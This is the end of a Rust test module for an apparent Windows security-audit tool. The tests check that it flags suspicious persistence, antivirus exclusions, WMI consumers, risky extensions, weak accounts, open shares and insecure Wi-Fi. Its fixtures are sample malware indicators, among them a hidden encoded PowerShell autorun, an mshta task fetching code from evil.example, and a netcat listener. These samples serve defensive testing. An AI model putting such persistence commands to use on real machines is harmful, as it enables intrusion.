        assert_eq!(find(&empty, "PowerShell 2.0").level, Level::Unknown);
    }

    #[test]
    fn suspicious_persistence_is_found_and_normal_entries_are_not() {
        let f = run("autorun=HKLM:|OneDrive|\"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\" /background\nautorun=HKCU:|Updater|powershell -w hidden -enc JAB4AA==\nautorun=HKCU:|Helper|C:\\Users\\eliot\\AppData\\Local\\Temp\\x7f.exe\ntask=\\Backup|C:\\Program Files\\Backup\\b.exe\ntask=\\Maj|mshta.exe http://evil.example/a.hta\nservice=Spooler|C:\\Windows\\System32\\spoolsv.exe|Auto|Running\nservice=Svc1|C:\\Users\\Public\\svc.exe|Auto|Running\n");
        let boot = find(&f, "Programmes suspects lancés au démarrage");
        assert_eq!(boot.level, Level::High);
        assert!(boot.detail.contains("Updater") && boot.detail.contains("Helper") && !boot.detail.contains("OneDrive"));
        let task = find(&f, "Tâches planifiées suspectes");
        assert!(task.detail.contains("Maj") && !task.detail.contains("Backup"));
        assert!(find(&f, "Services dans des emplacements douteux").detail.contains("Svc1"));
        let ok = run("autorun=HKLM:|OneDrive|\"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\"\n");
        assert_eq!(find(&ok, "Programmes lancés au démarrage").level, Level::Ok);
    }

    #[test]
    fn odd_folders_defender_exclusions_and_wmi() {
        let f = run("odd=C:\\Users\\eliot\\AppData\\Local\\Temp\\facture.pdf.exe|1000\nexcl=C:\\Users\\eliot\\Downloads\nexcl=C:\\Outils\nwmi=CommandLineEventConsumer|Updater\n");
        assert_eq!(find(&f, "Programmes dans des dossiers inhabituels").level, Level::High);
        let d = find(&f, "Exclusions de l'antivirus dangereuses");
        assert!(d.detail.contains("Downloads"));
        assert_eq!(find(&f, "Abonnements WMI").level, Level::High);
        let mild = run("excl=C:\\Outils\n");
        assert_eq!(find(&mild, "Exclusions de l'antivirus").level, Level::Low);
    }

    #[test]
    fn extensions_accounts_and_network_exposure() {
        let f = run("ext=Chrome|abc|Super Offre|<all_urls>,cookies,webRequest\next=Chrome|def|Dark mode|storage\nadmin=PC\\eliot|User|Local\nadmin=PC\\bob|User|Local\nadmin=PC\\Administrateur|User|Local\nnopwd=bob\npwdnever=eliot\nshare=Docs|C:\\Docs|1\nlisten=445|System\nlisten=9999|nc\nwifi=Cafe|Authentification : WEP\nwifi=Gare|Authentification : Ouvert\nwifi=Maison|Authentification : WPA2-Personnel\nproxy.on=1\nproxy.server=10.9.9.9:3128\ndns=Ethernet|185.1.2.3\n");
        assert!(find(&f, "Extensions de navigateur très permissives").detail.contains("Super Offre"));
        assert_eq!(find(&f, "Nombreux administrateurs").level, Level::Medium);
        assert_eq!(find(&f, "Comptes sans mot de passe obligatoire").level, Level::High);
        assert_eq!(find(&f, "Mots de passe qui n'expirent").level, Level::Low);
        assert_eq!(find(&f, "Partages ouverts").level, Level::High);
        assert!(find(&f, "Programmes joignables").detail.contains("nc (port 9999)"));
        let wep = find(&f, "Wi-Fi mémorisé en WEP");
        assert!(wep.detail.contains("Cafe") && !wep.detail.contains("Maison"));
        let open = find(&f, "Wi-Fi ouverts");
        assert!(open.detail.contains("Gare") && !open.detail.contains("Maison"));
        assert_eq!(find(&f, "Proxy").level, Level::Medium);
        assert_eq!(find(&f, "Serveur DNS inhabituel").level, Level::Medium);
    }

    #[test]
    fn every_problem_has_a_fix() {
        let f = run("smartscreen=Off\nlsa.ppl=0\nwdigest=1\ncredguard=0\noffice.vba.Word=1\npsv2=Enabled\nsmb.sign=False\nllmnr=default\nnetbios.on=1\neventlog=Stopped\nautorun=HKCU:|U|powershell -enc AA\ntask=\\T|mshta http://x\nservice=S|C:\\Users\\Public\\s.exe|Auto|Running\nodd=C:\\Users\\a\\AppData\\Local\\Temp\\a.pdf.exe|1\nexcl=C:\\Users\\a\nwmi=C|N\next=Chrome|a|X|<all_urls>,cookies,tabs\nadmin=a|U|L\nadmin=b|U|L\nadmin=c|U|L\nnopwd=a\npwdnever=a\nshare=D|C:\\D|1\nlisten=1|x\nwifi=A|WEP\nwifi=B|Open\nproxy.on=1\nproxy.server=1.2.3.4:80\ndns=E|185.1.1.1\n");
        for x in f.iter().filter(|x| x.level < Level::Ok) {
            assert!(!x.fix.is_empty() && !x.detail.is_empty(), "{}", x.title);
        }
    }

    #[test]
    fn missing_powershell_is_reported() {
        use super::super::host::FakeHost;
        let f = checks(&FakeHost::windows(&[]));
        assert_eq!((f.len(), f[0].level), (1, Level::Unknown));
    }
}
